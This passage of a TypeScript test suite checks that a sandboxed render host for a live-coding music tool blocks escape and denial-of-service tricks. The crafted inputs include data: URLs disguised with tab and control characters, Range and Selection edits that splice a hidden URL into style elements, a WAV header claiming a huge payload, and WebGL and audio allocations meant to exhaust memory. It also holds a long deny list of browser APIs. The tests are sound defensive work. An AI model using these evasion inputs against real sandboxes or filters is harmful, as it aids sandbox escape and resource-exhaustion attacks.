      const svgSpoofBlocked = mustThrow(() => {
        img.src = `data:image/svg+xml;base64,${hugeB64}`;
      });
      const tabSchemeBlocked = mustThrow(() => {
        img.src = `d\tata:image/png;base64,${hugeB64}`;
      });
      const c0SrcsetBlocked = mustThrow(() => {
        img.srcset = `\x01data:image/png;base64,${hugeB64} 1x`;
      });
      const tabBase64Blocked = mustThrow(() => {
        img.src = `data:image/png;ba\tse64,${hugeB64}`;
      });

      const input = document.createElement("input");
      const link = document.createElement("link");
      const source = document.createElement("source");
      const domSinksBlocked =
        mustThrow(() => { input.src = hugeUrl; }) &&
        mustThrow(() => { document.createElement("video"); }) &&
        mustThrow(() => { document.createElement("audio"); }) &&
        mustThrow(() => { link.href = hugeUrl; }) &&
        mustThrow(() => { link.imageSrcset = `${hugeUrl} 1x`; }) &&
        mustThrow(() => { link.setAttribute("imagesrcset", `${hugeUrl} 1x`); }) &&
        mustThrow(() => { link.rel = "preconnect"; }) &&
        mustThrow(() => { document.head.appendChild(link); }) &&
        mustThrow(() => { source.src = hugeUrl; });

      const sheet = new CSSStyleSheet();
      sheet.insertRule("@media all {}", 0);
      const mediaRule = sheet.cssRules[0] as CSSGroupingRule;
      const groupRuleBlocked = mustThrow(() => {
        mediaRule.insertRule(`body { background: url("${hugeUrl}"); }`, 0);
      });
      const addRuleBlocked =
        typeof (sheet as unknown as { addRule?: (s: string, r: string) => void }).addRule === "function"
          ? mustThrow(() => {
              (sheet as unknown as { addRule: (s: string, r: string) => void }).addRule("body", `background: url("${hugeUrl}")`);
            })
          : true;
      sheet.insertRule("@keyframes p22 {}", 1);
      const kfRule = sheet.cssRules[1] as CSSKeyframesRule;
      const kfRuleBlocked = mustThrow(() => {
        kfRule.appendRule(`from { background: url("${hugeUrl}"); }`);
      });
      const regPropBlocked =
        typeof (CSS as unknown as { registerProperty?: (d: Record<string, unknown>) => void }).registerProperty === "function"
          ? mustThrow(() => {
              (CSS as unknown as { registerProperty: (d: Record<string, unknown>) => void }).registerProperty({
                name: "--p22-img",
                syntax: "*",
                inherits: false,
                initialValue: `url("${hugeUrl}")`,
              });
            })
          : true;

      const animEl = document.createElement("div");
      // Pass 48: Reused desktop frames disable Element.prototype.animate(), CSSAnimation/CSSTransition,
      // and HTMLMediaElement.prototype.remote outright so animations/RemotePlayback cannot persist across evals.
      const animateDisabled = mustThrow(() => {
        animEl.animate([{ opacity: 0 }, { opacity: 1 }], { duration: 10 });
      });
      const animateArrayBlocked = mustThrow(() => {
        animEl.animate([{ backgroundImage: `url("${hugeUrl}")` }], { duration: 10 });
      });
      const animateObjBlocked = mustThrow(() => {
        animEl.animate({ backgroundImage: [`url("${hugeUrl}")`, "none"] }, { duration: 10 });
      });
      const cssAnimationBlocked =
        typeof (globalThis as { Animation?: unknown }).Animation === "undefined" &&
        typeof (globalThis as { CSSAnimation?: unknown }).CSSAnimation === "undefined" &&
        typeof (globalThis as { CSSTransition?: unknown }).CSSTransition === "undefined";
      const mediaRemoteDesc =
        typeof HTMLMediaElement !== "undefined" ? Object.getOwnPropertyDescriptor(HTMLMediaElement.prototype, "remote") : undefined;
      const mediaRemoteDisabled =
        mustThrow(() => { document.createElement("video"); }) &&
        mustThrow(() => { document.createElement("audio"); }) &&
        Boolean(mediaRemoteDesc && mediaRemoteDesc.configurable === false && mediaRemoteDesc.get?.() === undefined);
      const kfCtorBlocked = mustThrow(() => {
        new KeyframeEffect(animEl, [{ backgroundImage: `url("${hugeUrl}")` }], { duration: 10 });
      });
      const kfObj = new KeyframeEffect(animEl, [{ opacity: 0 }, { opacity: 1 }], { duration: 10 });
      kfObj.setKeyframes([{ backgroundImage: `url("${smallUrl}")`, offset: 0 }, { backgroundImage: "none", offset: 1 }]);
      const kfSetBlocked = mustThrow(() => {
        kfObj.setKeyframes({ backgroundImage: `url("${hugeUrl}")` });
      });

      // Range <style> mutation guards: insertNode mid-text splice, deleteContents, extractContents, surroundContents.
      const st1 = document.createElement("style");
      const t1 = document.createTextNode(`body{background:url('da')/*ta:image/png;base64,${hugeB64}*/}`);
      st1.appendChild(t1);
      const rIns = document.createRange();
      rIns.setStart(t1, 23); // right after "da"
      rIns.collapse(true);
      const rangeInsertSpliceBlocked = mustThrow(() => {
        rIns.insertNode(document.createTextNode(`ta:image/png;base64,${hugeB64}')/*`));
      });

      const st2 = document.createElement("style");
      const t2 = document.createTextNode(`body{background:url('daXXXta:image/png;base64,${hugeB64}')}`);
      st2.appendChild(t2);
      const rDel = document.createRange();
      rDel.setStart(t2, 23);
      rDel.setEnd(t2, 26); // "XXX"
      const rangeDeleteBlocked = mustThrow(() => {
        rDel.deleteContents();
      });
      const rangeExtractBlocked = mustThrow(() => {
        rDel.extractContents();
      });

      const hostDiv = document.createElement("div");
      const t3 = document.createTextNode(`body{background:url("${hugeUrl}")}`);
      hostDiv.appendChild(t3);
      const rSur = document.createRange();
      rSur.selectNodeContents(hostDiv);
      const rangeSurroundBlocked = mustThrow(() => {
        rSur.surroundContents(document.createElement("style"));
      });

      // Cross-boundary Range.surroundContents(fragment) starting at end of <style> text `url("da`
      // and ending outside <style> with fragment completing `ta:image/png;base64,...` must be blocked by our CSS guard.
      const surWrap = document.createElement("div");
      const surSt = document.createElement("style");
      const surStTxt = document.createTextNode(`body{background:url("da`);
      surSt.appendChild(surStTxt);
      const surTail = document.createTextNode("harmless");
      surWrap.appendChild(surSt);
      surWrap.appendChild(surTail);
      const rSurFrag = document.createRange();
      rSurFrag.setStart(surStTxt, surStTxt.data.length);
      rSurFrag.setEnd(surTail, 4);
      const frag = document.createDocumentFragment();
      frag.appendChild(document.createTextNode(`ta:image/png;base64,${hugeB64}")}`));
      let rangeSurroundFragCssBlocked = false;
      try {
        rSurFrag.surroundContents(frag);
      } catch (err) {
        rangeSurroundFragCssBlocked = /HTMLStyleElement CSS rejected/i.test(String(err));
      }

      // Element child separating direct Text children inside <style> must NOT mask `data:` from the guard
      // (Chromium builds <style> stylesheets from direct Text children only, ignoring element descendants).
      const sepSt = document.createElement("style");
      sepSt.appendChild(document.createTextNode(`body{background:url("da`));
      const sepSpan = document.createElement("span");
      sepSpan.textContent = "BREAK";
      sepSt.appendChild(sepSpan);
      const styleElementSeparatorBlocked = mustThrow(() => {
        sepSt.appendChild(document.createTextNode(`ta:image/png;base64,${hugeB64}")}`));
      });

      // Wrapping a separator substring inside <style> with an Element via Range.surroundContents(span)
      // removes that text from direct Text children and merges the flanking halves into `data:`.
      const wrapSepSt = document.createElement("style");
      const wrapSepTxt = document.createTextNode(`body{background:url("daBREAKta:image/png;base64,${hugeB64}")}`);
      wrapSepSt.appendChild(wrapSepTxt);
      const rWrapSep = document.createRange();
      rWrapSep.setStart(wrapSepTxt, 23);
      rWrapSep.setEnd(wrapSepTxt, 28);
      const rangeSurroundSpanSeparatorBlocked = mustThrow(() => {
        rWrapSep.surroundContents(document.createElement("span"));
      });

      // Range.surroundContents(<style>) on a <div> whose direct Text children are separated by <span>BREAK</span>
      // must validate the direct Text child concatenation (`data:`), not `Range.prototype.toString()`.
      const splitDiv = document.createElement("div");
      splitDiv.appendChild(document.createTextNode(`body{background:url("da`));
      const splitSpan = document.createElement("span");
      splitSpan.textContent = "BREAK";
      splitDiv.appendChild(splitSpan);
      splitDiv.appendChild(document.createTextNode(`ta:image/png;base64,${hugeB64}")}`));
      const rSplitSur = document.createRange();
      rSplitSur.selectNodeContents(splitDiv);
      const rangeSurroundSplitDivBlocked = mustThrow(() => {
        rSplitSur.surroundContents(document.createElement("style"));
      });

      // Moving a middle separator Text child OUT of <style> into another element merges the remaining Text children.
      const moveSepSt = document.createElement("style");
      const moveT1 = document.createTextNode(`body{background:url("da`);
      const moveT2 = document.createTextNode("BREAK");
      const moveT3 = document.createTextNode(`ta:image/png;base64,${hugeB64}")}`);
      moveSepSt.append(moveT1, moveT2, moveT3);
      const moveOutHost = document.createElement("div");
      const styleMoveOutSeparatorBlocked = mustThrow(() => {
        moveOutHost.appendChild(moveT2);
      });

      // Selection.prototype.deleteFromDocument() on a range inside <style> must also be blocked.
      const selSt = document.createElement("style");
      const selTxt = document.createTextNode(`body{background:url("daXXXta:image/png;base64,${hugeB64}")}`);
      selSt.appendChild(selTxt);
      document.head.appendChild(selSt);
      let selectionDeleteBlocked = false;
      try {
        const sel = window.getSelection();
        if (sel) {
          sel.removeAllRanges();
          const sr = document.createRange();
          sr.setStart(selTxt, 23);
          sr.setEnd(selTxt, 26);
          sel.addRange(sr);
          selectionDeleteBlocked = mustThrow(() => {
            sel.deleteFromDocument();
          });
          sel.removeAllRanges();
        }
      } finally {
        selSt.remove();
      }

      // Legitimate non-image data:audio/* on HTMLSourceElement.src must be allowed, while
      // oversized raster PNG bytes disguised as data:audio/* must still be blocked.
      const mediaSource = document.createElement("source");
      let mediaSourceAudioOk = false;
      try {
        mediaSource.src = "data:audio/wav;base64,UklGRiQAAABXQVZFZm10IBAAAAABAAEAQB8AAIA+AAACABAAZGF0YQAAAAA=";
        mediaSourceAudioOk = true;
      } catch {
        mediaSourceAudioOk = false;
      }
      const mediaSourceSpoofedRasterBlocked = mustThrow(() => {
        mediaSource.src = `data:audio/wav;base64,${hugeB64}`;
      });

      // Benign Range operations on harmless text must continue to work cleanly (proving AbstractRange getters resolve).
      const safeDiv = document.createElement("div");
      const safeTxt = document.createTextNode("hello world");
      safeDiv.appendChild(safeTxt);
      const safeRange = document.createRange();
      safeRange.setStart(safeTxt, 5);
      safeRange.setEnd(safeTxt, 11);
      safeRange.deleteContents();
      safeRange.insertNode(document.createTextNode("!"));
      const safeRangeOk = safeDiv.textContent === "hello!";

      return {
        mimeSmuggleBlocked,
        svgSpoofBlocked,
        tabSchemeBlocked,
        c0SrcsetBlocked,
        tabBase64Blocked,
        domSinksBlocked,
        groupRuleBlocked,
        addRuleBlocked,
        kfRuleBlocked,
        regPropBlocked,
        animateDisabled,
        animateArrayBlocked,
        animateObjBlocked,
        cssAnimationBlocked,
        mediaRemoteDisabled,
        kfCtorBlocked,
        kfSetBlocked,
        rangeInsertSpliceBlocked,
        rangeDeleteBlocked,
        rangeExtractBlocked,
        rangeSurroundBlocked,
        rangeSurroundFragCssBlocked,
        styleElementSeparatorBlocked,
        rangeSurroundSpanSeparatorBlocked,
        rangeSurroundSplitDivBlocked,
        styleMoveOutSeparatorBlocked,
        selectionDeleteBlocked,
        mediaSourceAudioOk,
        mediaSourceSpoofedRasterBlocked,
        safeRangeOk,
      };
    });
    assert.deepEqual(pass22FrameCheck, {
      mimeSmuggleBlocked: true,
      svgSpoofBlocked: true,
      tabSchemeBlocked: true,
      c0SrcsetBlocked: true,
      tabBase64Blocked: true,
      domSinksBlocked: true,
      groupRuleBlocked: true,
      addRuleBlocked: true,
      kfRuleBlocked: true,
      regPropBlocked: true,
      animateDisabled: true,
      animateArrayBlocked: true,
      animateObjBlocked: true,
      cssAnimationBlocked: true,
      mediaRemoteDisabled: true,
      kfCtorBlocked: true,
      kfSetBlocked: true,
      rangeInsertSpliceBlocked: true,
      rangeDeleteBlocked: true,
      rangeExtractBlocked: true,
      rangeSurroundBlocked: true,
      rangeSurroundFragCssBlocked: true,
      styleElementSeparatorBlocked: true,
      rangeSurroundSpanSeparatorBlocked: true,
      rangeSurroundSplitDivBlocked: true,
      styleMoveOutSeparatorBlocked: true,
      selectionDeleteBlocked: true,
      mediaSourceAudioOk: true,
      mediaSourceSpoofedRasterBlocked: true,
      safeRangeOk: true,
    });
    assert.deepEqual(pageErrors, []);
  } finally {
    await browser.close();
    assetSrv.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("CLI render host initScript blocks child-iframe WebRTC escapes, cumulative audio OOMs, and oversized decodeAudioData", async () => {
  const host = await openRenderHost({ offline: true, allowUrl: urlPolicy([]) });
  try {
    await host.fresh();
    const check = (await invokeRender(host.page, "check", {
      code: `
          let iframeBlocked = false;
          try { document.createElement('iframe'); } catch { iframeBlocked = true; }
          if (!iframeBlocked) throw new Error('CLI_IFRAME_NOT_BLOCKED');
          let domImplBlocked = false;
          try { document.implementation.createDocument('http://www.w3.org/1999/xhtml', 'iframe', null); } catch { domImplBlocked = true; }
          if (!domImplBlocked) throw new Error('CLI_DOMIMPL_NOT_BLOCKED');
          if (typeof XMLHttpRequest !== 'undefined') throw new Error('CLI_XHR_NOT_DISABLED');
          if (window.open('about:blank') !== null) throw new Error('CLI_WINDOW_OPEN_NOT_NULL');
          if (navigator.serviceWorker !== undefined) throw new Error('CLI_SW_PRESENT');
          if (Object.getOwnPropertyDescriptor(Element.prototype, 'insertAdjacentElement')?.configurable !== false) throw new Error('CLI_INSERT_ADJ_EL_CONFIGURABLE');
          if (Object.getOwnPropertyDescriptor(CharacterData.prototype, 'replaceWith')?.configurable !== false) throw new Error('CLI_CHARDATA_CONFIGURABLE');
          let htmlBlocked = false;
          try { document.body.innerHTML = '<iframe></iframe>'; } catch { htmlBlocked = true; }
          if (!htmlBlocked) throw new Error('CLI_INNERHTML_NOT_BLOCKED');
          for (const g of ['webkitMediaStream','MediaStreamTrackProcessor','MediaStreamTrackGenerator','FencedFrameConfig','Fence','fence','Sanitizer']) {
            if (typeof globalThis[g] !== 'undefined') throw new Error('CLI_P21_GLOBAL_PRESENT:' + g);
          }
          let cliExecCmdBlocked = false;
          try { document.execCommand('insertHTML', false, '<iframe></iframe>'); } catch { cliExecCmdBlocked = true; }
          if (!cliExecCmdBlocked || window.length !== 0 || document.querySelectorAll('iframe').length !== 0) throw new Error('CLI_EXECCOMMAND_NOT_BLOCKED');
          const cp21Div = document.createElement('div');
          for (const m of ['setHTML','setHTMLUnsafe','appendHTML','appendHTMLUnsafe','streamAppendHTML','streamAppendHTMLUnsafe']) {
            if (typeof cp21Div[m] === 'function') {
              let mb = false;
              try { cp21Div[m]('<iframe></iframe>'); } catch { mb = true; }
              if (!mb) throw new Error('CLI_HTML_METHOD_NOT_BLOCKED:' + m);
            }
          }
          // XMLHttpRequest is removed completely in the CLI render host (matching desktop strudel/main.ts).
          let cliStyleDataBlocked = false;
          try {
            const st = document.createElement('style');
            st.appendChild(document.createTextNode('body{background:url(data:image/png;base64,AAAA)}'));
          } catch { cliStyleDataBlocked = true; }
          if (!cliStyleDataBlocked) throw new Error('CLI_STYLE_DATA_NOT_BLOCKED');
          let cliStyleInnerTextBlocked = false;
          try {
            const st2 = document.createElement('style');
            st2.innerText = 'body{background:url(data:image/png;base64,AAAA)}';
            document.head.appendChild(st2);
          } catch { cliStyleInnerTextBlocked = true; }
          if (!cliStyleInnerTextBlocked) throw new Error('CLI_STYLE_INNERTEXT_NOT_BLOCKED');
          // Already-inserted safe <style> must block direct mutations via textContent, nodeValue, CharacterData.*,
          // insertAdjacentText, and nested descendants while preserving canvas Attr.textContent clamping.
          const liveSt = document.createElement('style');
          const liveTxt = document.createTextNode('body{color:black}');
          liveSt.appendChild(liveTxt);
          document.head.appendChild(liveSt);
          try {
            let mutBlocked = 0;
            try { liveSt.textContent = 'body{background:url(data:image/png;base64,AAAA)}'; } catch { mutBlocked++; }
            try { liveTxt.nodeValue = 'body{background:url(data:image/png;base64,AAAA)}'; } catch { mutBlocked++; }
            try { liveTxt.data = 'body{background:url(data:image/png;base64,AAAA)}'; } catch { mutBlocked++; }
            try { liveTxt.appendData('url(data:image/png;base64,AAAA)'); } catch { mutBlocked++; }
            try { liveSt.insertAdjacentText('beforeend', 'url(data:image/png;base64,AAAA)'); } catch { mutBlocked++; }
            const nSpan = document.createElement('span');
            liveSt.appendChild(nSpan);
            try { nSpan.appendChild(document.createTextNode('url(data:image/png;base64,AAAA)')); } catch { mutBlocked++; }
            try { liveSt.textContent = 'body{background:url(d\tata:image/png;base64,AAAA)}'; } catch { mutBlocked++; }
            try { liveSt.textContent = 'body{background:url(\x01data:image/png;base64,AAAA)}'; } catch { mutBlocked++; }
            // Range <style> mutation guards: insertNode mid-text splice, deleteContents, extractContents, surroundContents.
            const rSt = document.createElement('style');
            const rTxt = document.createTextNode('body{background:url(daXXXta:image/png;base64,AAAA)}');
            rSt.appendChild(rTxt);
            const r1 = document.createRange();
            r1.setStart(rTxt, 22);
            r1.setEnd(rTxt, 25);
            try { r1.deleteContents(); } catch { mutBlocked++; }
            try { r1.extractContents(); } catch { mutBlocked++; }
            const r2 = document.createRange();
            r2.setStart(rTxt, 22);
            r2.collapse(true);
            try { r2.insertNode(document.createTextNode('ta:image/png;base64,AAAA)/*')); } catch { mutBlocked++; }
            const rDiv = document.createElement('div');
            rDiv.appendChild(document.createTextNode('body{background:url(data:image/png;base64,AAAA)}'));
            const r3 = document.createRange();
            r3.selectNodeContents(rDiv);
            try { r3.surroundContents(document.createElement('style')); } catch { mutBlocked++; }
            // Cross-boundary surroundContents(fragment) splicing into <style> ending in url(da must be rejected by CSS guard.
            const sWrap = document.createElement('div');
            const sSt = document.createElement('style');
            const sStTxt = document.createTextNode('body{background:url(da');
            sSt.appendChild(sStTxt);
            const sTail = document.createTextNode('harmless');
            sWrap.appendChild(sSt);
            sWrap.appendChild(sTail);
            const r4 = document.createRange();
            r4.setStart(sStTxt, sStTxt.data.length);
            r4.setEnd(sTail, 4);
            const sFrag = document.createDocumentFragment();
            sFrag.appendChild(document.createTextNode('ta:image/png;base64,AAAA)}'));
            try { r4.surroundContents(sFrag); } catch (e) { if (/Embedding data: URLs/.test(String(e))) mutBlocked++; }
            // Element child separating direct Text children inside <style>, Range.surroundContents(span),
            // Range.surroundContents(<style>) on element-separated div, and moving a separator Text node out of <style>.
            const sepSt = document.createElement('style');
            sepSt.appendChild(document.createTextNode('body{background:url(da'));
            const sepEl = document.createElement('span');
            sepEl.textContent = 'BREAK';
            sepSt.appendChild(sepEl);
            try { sepSt.appendChild(document.createTextNode('ta:image/png;base64,AAAA)}')); } catch (e) { if (/Embedding data: URLs/.test(String(e))) mutBlocked++; }
            const rSpan = document.createRange();
            rSpan.setStart(rTxt, 22);
            rSpan.setEnd(rTxt, 25);
            try { rSpan.surroundContents(document.createElement('span')); } catch (e) { if (/Embedding data: URLs/.test(String(e))) mutBlocked++; }
            const splitDiv = document.createElement('div');
            splitDiv.appendChild(document.createTextNode('body{background:url(da'));
            const splitSp = document.createElement('span');
            splitSp.textContent = 'BREAK';
            splitDiv.appendChild(splitSp);
            splitDiv.appendChild(document.createTextNode('ta:image/png;base64,AAAA)}'));
            const rSplit = document.createRange();
            rSplit.selectNodeContents(splitDiv);
            try { rSplit.surroundContents(document.createElement('style')); } catch (e) { if (/Embedding data: URLs/.test(String(e))) mutBlocked++; }
            const mvSt = document.createElement('style');
            const mv1 = document.createTextNode('body{background:url(da');
            const mv2 = document.createTextNode('BREAK');
            const mv3 = document.createTextNode('ta:image/png;base64,AAAA)}');
            mvSt.append(mv1, mv2, mv3);
            const mvHost = document.createElement('div');
            try { mvHost.appendChild(mv2); } catch (e) { if (/Embedding data: URLs/.test(String(e))) mutBlocked++; }
            if (mutBlocked !== 17) throw new Error('CLI_STYLE_DIRECT_MUTATION_NOT_BLOCKED:' + mutBlocked);
          } finally {
            liveSt.remove();
          }
          const attrCanvas = document.createElement('canvas');
          attrCanvas.setAttribute('width', '8');
          const wAttr = attrCanvas.getAttributeNode('width');
          if (wAttr) {
            wAttr.textContent = '65535';
            if (attrCanvas.width > 4096) throw new Error('CLI_CANVAS_ATTR_TEXTCONTENT_UNCAPPED:' + attrCanvas.width);
          }
          if (window.length !== 0 || document.querySelectorAll('iframe').length !== 0) throw new Error('CLI_CHILD_FRAME_LEAKED');
          if (typeof DOMParser !== 'undefined' || typeof XSLTProcessor !== 'undefined' || typeof WebAssembly !== 'undefined') throw new Error('CLI_GLOBALS_PRESENT');
          for (const k of ['AudioData','VideoFrame','ImageDecoder','AudioDecoder','VideoDecoder','AudioEncoder','VideoEncoder','EncodedAudioChunk','EncodedVideoChunk','MediaRecorder','MediaSource','ManagedMediaSource','indexedDB','caches','localStorage','sessionStorage','BroadcastChannel','Notification','PaymentRequest','WebSocketStream','WebTransport','EventSource','cookieStore','webkitRequestFileSystem','webkitResolveLocalFileSystemURL','FileSystemWritableFileStream','navigation','speechSynthesis','SpeechSynthesisUtterance','MediaStream','MediaStreamTrack','RTCDataChannel','EyeDropper','Serial','USB','HID','Bluetooth','BarcodeDetector','CompressionStream','DecompressionStream','FontFace']) {
            if (typeof globalThis[k] !== 'undefined') throw new Error('CLI_BLOCKED_GLOBAL_PRESENT:' + k);
          }
          let cliFontAddBlocked = false;
          try { document.fonts.add({}); } catch { cliFontAddBlocked = true; }
          if (!cliFontAddBlocked) throw new Error('CLI_FONTFACESET_ADD_NOT_BLOCKED');
          for (const p of ['gpu','storage','locks','clipboard','mediaDevices','bluetooth','usb','hid','serial','credentials','wakeLock','geolocation','vibrate','share','canShare','getBattery','keyboard','presentation','managed','xr']) {
            if (navigator[p] !== undefined) throw new Error('CLI_NAV_PROP_PRESENT:' + p);
          }
          if (Object.getOwnPropertyDescriptor(AudioScheduledSourceNode.prototype, 'onended')?.configurable !== false) throw new Error('CLI_ONENDED_CONFIGURABLE');
          if (Object.getOwnPropertyDescriptor(AudioScheduledSourceNode.prototype, 'addEventListener')?.configurable !== false) throw new Error('CLI_AUDIO_ADDEL_CONFIGURABLE');
          if (navigator.sendBeacon('https://example.com', 'x') !== false) throw new Error('CLI_SENDBEACON_NOT_FALSE');
          let cliMidiBlocked = false;
          try { navigator.requestMIDIAccess(); } catch { cliMidiBlocked = true; }
          if (!cliMidiBlocked) throw new Error('CLI_MIDI_NOT_BLOCKED');
          if (alert('x') !== undefined || confirm('x') !== false || prompt('x') !== null || print() !== undefined) throw new Error('CLI_MODALS_NOT_NOOP');
          if (document.cookie !== '') throw new Error('CLI_COOKIE_GET_NOT_EMPTY');
          let cliCookieBlocked = false;
          try { document.cookie = 'a=1'; } catch { cliCookieBlocked = true; }
          if (!cliCookieBlocked) throw new Error('CLI_COOKIE_SET_NOT_BLOCKED');
          // 2D graphics surface & WebGL GPU caps must apply in the CLI render host.
          const cid = new ImageData(8192, 8192);
          if (cid.width > 4096 || cid.height > 4096) throw new Error('CLI_IMAGEDATA_UNCAPPED');
          const coc = new OffscreenCanvas(16384, 16384);
          if (coc.width > 4096 || coc.height > 4096) throw new Error('CLI_OFFSCREEN_UNCAPPED');
          const cc = document.createElement('canvas');
          const cgl = cc.getContext('webgl2') || cc.getContext('webgl');
          if (cgl) {
            const cbuf = cgl.createBuffer();
            cgl.bindBuffer(cgl.ARRAY_BUFFER, cbuf);
            let cbufBlocked = false;
            try { cgl.bufferData(cgl.ARRAY_BUFFER, 64 * 1024 * 1024, cgl.STATIC_DRAW); } catch { cbufBlocked = true; }
            if (!cbufBlocked) throw new Error('CLI_WEBGL_BUF_NOT_BLOCKED');
            let cbufStrBlocked = false;
            try { cgl.bufferData(cgl.ARRAY_BUFFER, '67108864', cgl.STATIC_DRAW); } catch { cbufStrBlocked = true; }
            if (!cbufStrBlocked) throw new Error('CLI_WEBGL_BUF_STR_NOT_BLOCKED');
            cgl.deleteBuffer(cbuf);
            // Unbound FBO renderbuffer delete & WebGL2 VAO buffer delete must stay budgeted until container deletion.
            const cfbs = [];
            let cliFboRbBlocked = false;
            try {
              for (let i = 0; i < 14; i++) {
                const fb = cgl.createFramebuffer();
                cgl.bindFramebuffer(cgl.FRAMEBUFFER, fb);
                const crb = cgl.createRenderbuffer();
                cgl.bindRenderbuffer(cgl.RENDERBUFFER, crb);
                cgl.renderbufferStorage(cgl.RENDERBUFFER, cgl.RGBA8 || cgl.RGBA4, 4096, 4096);
                cgl.framebufferRenderbuffer(cgl.FRAMEBUFFER, cgl.COLOR_ATTACHMENT0, cgl.RENDERBUFFER, crb);
                cgl.bindFramebuffer(cgl.FRAMEBUFFER, null);
                cgl.bindRenderbuffer(cgl.RENDERBUFFER, null);
                cgl.deleteRenderbuffer(crb);
                cfbs.push(fb);
              }
            } catch { cliFboRbBlocked = true; }
            for (const fb of cfbs) cgl.deleteFramebuffer(fb);
            if (!cliFboRbBlocked || cfbs.length === 0) throw new Error('CLI_WEBGL_FBO_RB_DELETE_BYPASS');
            if (typeof cgl.createVertexArray === 'function') {
              const cvaos = [];
              let cliVaoBlocked = false;
              try {
                for (let i = 0; i < 26; i++) {
                  const vao = cgl.createVertexArray();
                  cgl.bindVertexArray(vao);
                  const vb = cgl.createBuffer();
                  cgl.bindBuffer(cgl.ARRAY_BUFFER, vb);
                  cgl.bufferData(cgl.ARRAY_BUFFER, 32 * 1024 * 1024, cgl.STATIC_DRAW);
                  cgl.vertexAttribPointer(0, 4, cgl.FLOAT, false, 0, 0);
                  cgl.bindVertexArray(null);
                  cgl.bindBuffer(cgl.ARRAY_BUFFER, null);
                  cgl.deleteBuffer(vb);
                  cvaos.push(vao);
                }
              } catch { cliVaoBlocked = true; }
              for (const vao of cvaos) cgl.deleteVertexArray(vao);
              if (!cliVaoBlocked || cvaos.length === 0) throw new Error('CLI_WEBGL_VAO_DELETE_BYPASS');
            }
          }
          let cliCsBlocked = false;
          try { cc.captureStream(); } catch { cliCsBlocked = true; }
          if (!cliCsBlocked) throw new Error('CLI_CAPTURESTREAM_NOT_BLOCKED');
          const ac = new OfflineAudioContext(1, 128, 44100);
          let cliDelayBlocked = false;
          try { ac.createDelay(179.99); } catch { cliDelayBlocked = true; }
          if (!cliDelayBlocked) throw new Error('CLI_DELAY_179_NOT_BLOCKED');
          let cliConvReuseBlocked = false;
          const cliIr = ac.createBuffer(2, 500000, 44100);
          const cliConvs = [];
          try {
            for (let i = 0; i < 10; i++) cliConvs.push(new ConvolverNode(ac, { buffer: cliIr }));
          } catch { cliConvReuseBlocked = true; }
          if (!cliConvReuseBlocked || cliConvs.length === 0) throw new Error('CLI_CONVOLVER_REUSE_NOT_BUDGETED');
          for (const cv of cliConvs) cv.buffer = null;
          let oacBlocked = false;
          try { new OfflineAudioContext(16, 16 * 1024 * 1024, 44100); } catch { oacBlocked = true; }
          if (!oacBlocked) throw new Error('CLI_OAC_NOT_BLOCKED');
          let oacNegBlocked = false;
          try { new OfflineAudioContext(1, -1, 44100); } catch { oacNegBlocked = true; }
          if (!oacNegBlocked) throw new Error('CLI_OAC_NEG_NOT_BLOCKED');
          let abBlocked = false;
          try { new AudioBuffer({ numberOfChannels: 16, length: 16 * 1024 * 1024, sampleRate: 44100 }); } catch { abBlocked = true; }
          if (!abBlocked) throw new Error('CLI_AB_NOT_BLOCKED');
          // Failed native allocation must roll back without charging budget.
          try { ac.createBuffer(1, 20000000, 0); } catch {}
          // Retaining individually permitted buffers beyond cumulative 32M budget must be rejected.
          const keep = [ac.createBuffer(1, 15000000, 44100), new AudioBuffer({ numberOfChannels: 1, length: 15000000, sampleRate: 44100 })];
          let cumBlocked = false;
          try { ac.createBuffer(1, 5000000, 44100); } catch { cumBlocked = true; }
          if (!cumBlocked || keep.length !== 2) throw new Error('CLI_CUMULATIVE_NOT_BLOCKED');
          s("sbd*2").room(0.4).delay(0.25)
        `,
      cycles: 1,
      seed: 0,
    })) as { ok: boolean; error: string | null };
    assert.equal(check.ok, true, check.error ?? "");

    // Verify decodeAudioData rejects crafted oversized WAV before native decoding while decoding a valid tiny WAV cleanly,
    // and verify CLI initScript hardens Worklet.prototype.addModule (inside active Strudel evaluation since post-reset
    // idle pages block untrusted OfflineAudioContext creation).
    await host.fresh();
    const decodeAndWorkletCheck = (await invokeRender(host.page, "check", {
      code: `
        const ac = new OfflineAudioContext(1, 128, 44100);
        const bigWav = new ArrayBuffer(44);
        const dv = new DataView(bigWav);
        [0x52, 0x49, 0x46, 0x46].forEach((b, i) => dv.setUint8(i, b));
        dv.setUint32(4, 36 + 128_000_000, true);
        [0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20].forEach((b, i) => dv.setUint8(8 + i, b));
        dv.setUint32(16, 16, true);
        dv.setUint16(20, 1, true);
        dv.setUint16(22, 1, true);
        dv.setUint32(24, 44100, true);
        dv.setUint32(28, 88200, true);
        dv.setUint16(32, 2, true);
        dv.setUint16(34, 16, true);
        [0x64, 0x61, 0x74, 0x61].forEach((b, i) => dv.setUint8(36 + i, b));
        dv.setUint32(40, 128_000_000, true);
        let bigBlocked = false;
        try { await ac.decodeAudioData(bigWav); } catch { bigBlocked = true; }
        if (!bigBlocked) throw new Error('DECODE_BIG_WAV_NOT_BLOCKED');
        const sfNull = await new Promise((resolveCb) => {
          void ac.decodeAudioData(bigWav.slice(0), (buf) => resolveCb(buf));
        });
        if (sfNull !== null) throw new Error('DECODE_SF_CALLBACK_NOT_NULL');
        const smallWav = new ArrayBuffer(44 + 256);
        const sdv = new DataView(smallWav);
        [0x52, 0x49, 0x46, 0x46].forEach((b, i) => sdv.setUint8(i, b));
        sdv.setUint32(4, 36 + 256, true);
        [0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20].forEach((b, i) => sdv.setUint8(8 + i, b));
        sdv.setUint32(16, 16, true);
        sdv.setUint16(20, 1, true);
        sdv.setUint16(22, 1, true);
        sdv.setUint32(24, 44100, true);
        sdv.setUint32(28, 88200, true);
        sdv.setUint16(32, 2, true);
        sdv.setUint16(34, 16, true);
        [0x64, 0x61, 0x74, 0x61].forEach((b, i) => sdv.setUint8(36 + i, b));
        sdv.setUint32(40, 256, true);
        const id3BigWav = new Uint8Array(10 + 44 + 417);
        id3BigWav.set([0x49, 0x44, 0x33, 0x03, 0x00, 0x00, 0, 0, 0, 0], 0);
        id3BigWav.set(new Uint8Array(bigWav), 10);
        id3BigWav.set([0xff, 0xfb, 0x90, 0x00], 54);
        let id3BigWavBlocked = false;
        try { await ac.decodeAudioData(id3BigWav.buffer); } catch { id3BigWavBlocked = true; }
